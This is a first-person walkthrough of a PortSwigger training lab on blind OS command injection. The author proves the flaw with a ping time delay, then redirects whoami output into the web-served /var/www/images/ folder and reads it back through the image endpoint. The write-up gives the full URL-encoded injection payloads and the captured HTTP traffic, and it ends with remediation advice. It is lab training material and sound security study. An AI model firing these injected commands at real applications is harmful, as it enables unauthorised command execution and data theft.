# PortSwigger Lab: Blind OS command injection with output redirection

**Difficulty:** Practitioner
**Target:** PortSwigger Web Security Academy

## Objective

This lab contains a blind OS command injection vulnerability in the feedback function. As with the previous blind lab, the application executes a shell command containing user-supplied details, but the output is never returned in the response. However, this lab provides a writable folder at `/var/www/images/`, which the application also uses to serve the product catalog's images. This creates an opportunity to redirect the injected command's output into that folder and then retrieve it via the existing image-loading endpoint. To solve the lab, I needed to execute `whoami` and retrieve its output using this technique.

![Lab overview](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/Lab%20overview.png)

## The Vulnerability Concept

This builds directly on the blind time-delay technique, but goes a step further by converting a purely blind injection into one with readable output — without ever seeing the command's stdout directly in the HTTP response. The key insight is that the application serves static image files from `/var/www/images/` via an endpoint like `/image?filename=<name>`. Since that folder is both writable by the vulnerable shell command and readable by the web server, an attacker can:

1. Inject a command that writes its output to a file inside `/var/www/images/` using shell output redirection (`>>` or `>`).
2. Request that file back through the normal image-loading URL to read the output as plain text.

Conceptually, the vulnerable backend logic resembles:

```bash
# pseudocode of the vulnerable backend logic
send_feedback_email("$name", "$email", "$subject", "$message")
# one of these fields is concatenated unsanitized into a shell command
```

And the retrieval mechanism relies on an endpoint such as:

```
GET /image?filename=<attacker_controlled_or_known_name>
```

which serves any file by name from the writable `/var/www/images/` directory, with no distinction made between legitimate product images and attacker-written files.

## Step-by-Step Exploitation & Automation Workflow

### 1. Reconnaissance

I opened the lab from the dashboard. The description confirmed the blind nature of the vulnerability, pointed out the writable `/var/www/images/` folder, and explained that the image-loading URL could be used to retrieve redirected output. The goal was to execute `whoami` and retrieve its output.

I accessed the lab and landed on the shop's homepage, noting the product catalog whose images are served from the writable folder mentioned in the brief.

![Storefront home page listing products](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/storefront_home.png)

### 2. Inspecting the Feedback Function

I opened the **Submit feedback** page and filled it with placeholder test values to establish a baseline request structure.

![Feedback form filled with test values](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/feedback_form_filled.png)

### 3. Intercepting and Analyzing Traffic Interception

With Burp Suite's proxy capturing traffic, I located the baseline `POST /feedback/submit` request and its `200 OK` JSON response in the HTTP history:

```http
POST /feedback/submit HTTP/2
Host: 0a020015030a61298217b5be00a6002b.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

csrf=XzHUCvX0o9rcJJYd5S31tA3g1BEpD5CE&name=test&email=test%40test.com&subject=test&message=test
```

```http
HTTP/2 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 2

{}
```

![Burp Proxy history showing the baseline POST /feedback/submit request and {} response](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/proxy_feedback_submit.png)

### 4. Confirming the Blind Injection Point

Before attempting output redirection, I first confirmed the injection point existed at all, reusing the time-delay technique from the earlier lab. I sent the request to Repeater and injected a `ping` payload into the `email` parameter:

```
email=test%40test.com%26ping+-c+10+8.8.8.8+%2*
```

An early, incomplete version of this payload returned quickly (732 milliseconds) with the normal `{}` response, which told me the injection wasn't yet correctly formed.

![Repeater showing an incomplete ping payload returning a fast 200 {} response](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/repeater_ping_attempt_200.png)

**How the payload works:**
- `%26` decodes to `&`, acting as a shell command separator.
- `ping+-c+10+8.8.8.8` runs `ping -c 10 8.8.8.8`, which takes roughly 10 seconds.
- A trailing `%23` (`#`) comments out any remaining characters from the original parameter.

Once completed correctly, the request took **10,850 milliseconds** to return (a `500 Internal Server Error` with `"Could not save"`), confirming the delay and therefore the injection point:

```
email=test%40test.com%26ping+-c+10+8.8.8.8+%23&subject=test&message=test
```

![Repeater showing the completed ping payload with a 10,850ms delayed 500 response](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/repeater_blind_delay_10s.png)

### 5. Crafting and Injecting the Whoami Payload

With the injection point confirmed, I replaced the `ping` command with `whoami`, still without any output redirection, to observe the normal (non-redirected) response behavior:

```
email=test%40test.com%26whoami+%23&subject=test&message=test
```

**How the payload works:**
- `%26` (`&`) separates the original command from the injected one.
- `whoami` executes to determine the current user.
- `%23` (`#`) comments out the remainder of the line.

This returned a fast `200 OK` with the usual `{}` body in 928 milliseconds — execution succeeded, but since the output is never reflected in the response, there was nothing visible yet.

![Repeater showing the whoami payload sent with a fast 200 {} response and no visible output](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/repeater_whoami_payload_sent.png)

### 6. Locating the Writable Image Folder Mechanism

I checked Burp's Proxy history for the requests made when the storefront loaded product images, confirming the application retrieves images via a `GET /image?filename=<name>` endpoint pointing at the writable `/var/www/images/` folder (e.g., `filename=17.jpg`, `filename=24.jpg`).

![Burp Proxy history showing GET /image?filename=X.jpg requests for product images](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/proxy_image_requests.png)

I sent one of these baseline image requests to Repeater to use as a template for retrieving my own redirected output file later:

```http
GET /image?filename=17.jpg HTTP/2
Host: 0a020015030a61298217b5be00a6002b.web-security-academy.net
```

![Repeater showing the baseline GET /image?filename=17.jpg request](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/repeater_image_baseline.png)

### 7. Crafting the Output Redirection Payload

I modified the `whoami` payload to redirect its output into a new file inside the writable `/var/www/images/` folder:

```
email=test%40test.com%26whoami+>>+/var/www/images/output.txt+%23&subject=test&message=test
```

**How the payload works:**
- `%26` (`&`) separates the original command from the injected one.
- `whoami` executes and produces its output (the current username) on stdout.
- `>>` redirects (appends) that stdout output into a file at `/var/www/images/output.txt`, a location the application already serves images from.
- `%23` (`#`) comments out the remainder of the original command line.

Sending this request returned the normal `200 OK` `{}` response in 952 milliseconds, with the file write happening silently server-side.

![Repeater showing the output-redirection payload sent with a 200 {} response](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/repeater_output_redirection.png)

### 8. Execution and Verification

I then reused the image-request template from Step 6, changing the `filename` parameter to the file I had just written:

```
GET /image?filename=output.txt HTTP/2
```

The response returned the contents of the file as plain text, successfully exfiltrating the blind command's output:

```http
HTTP/2 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 13

peter-NQDPfT
```

![Repeater showing GET /image?filename=output.txt returning the username peter-NQDPfT, with the lab marked Solved](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/repeater_output_txt_retrieved.png)

The application registered the lab as solved as soon as the output was successfully retrieved this way.

![Lab solved confirmation banner](images/Blind%20OS%20Command%20Injection%20Output%20Redirection/lab_solved_banner.png)

## Remediation

1. **Avoid passing user input to OS commands entirely.** Use built-in library functions or APIs for functionality like sending feedback/email notifications, rather than shelling out with user-supplied form fields.
2. **Lock down writable directories that are also web-servable.** A folder that is both writable by application/shell processes and directly servable to the public (such as `/var/www/images/`) should never be the same directory; separate the two so that an injected command cannot write a file an attacker can later retrieve over HTTP.
3. **Use strict input validation, allow-lists, and parameterized execution.** Reject shell metacharacters (`&`, `|`, `;`, `#`, `>`, backticks, etc.) in all user-supplied fields, and where a subprocess is unavoidable, pass arguments as a discrete array rather than an interpolated string so redirection operators and command separators are never given special meaning.
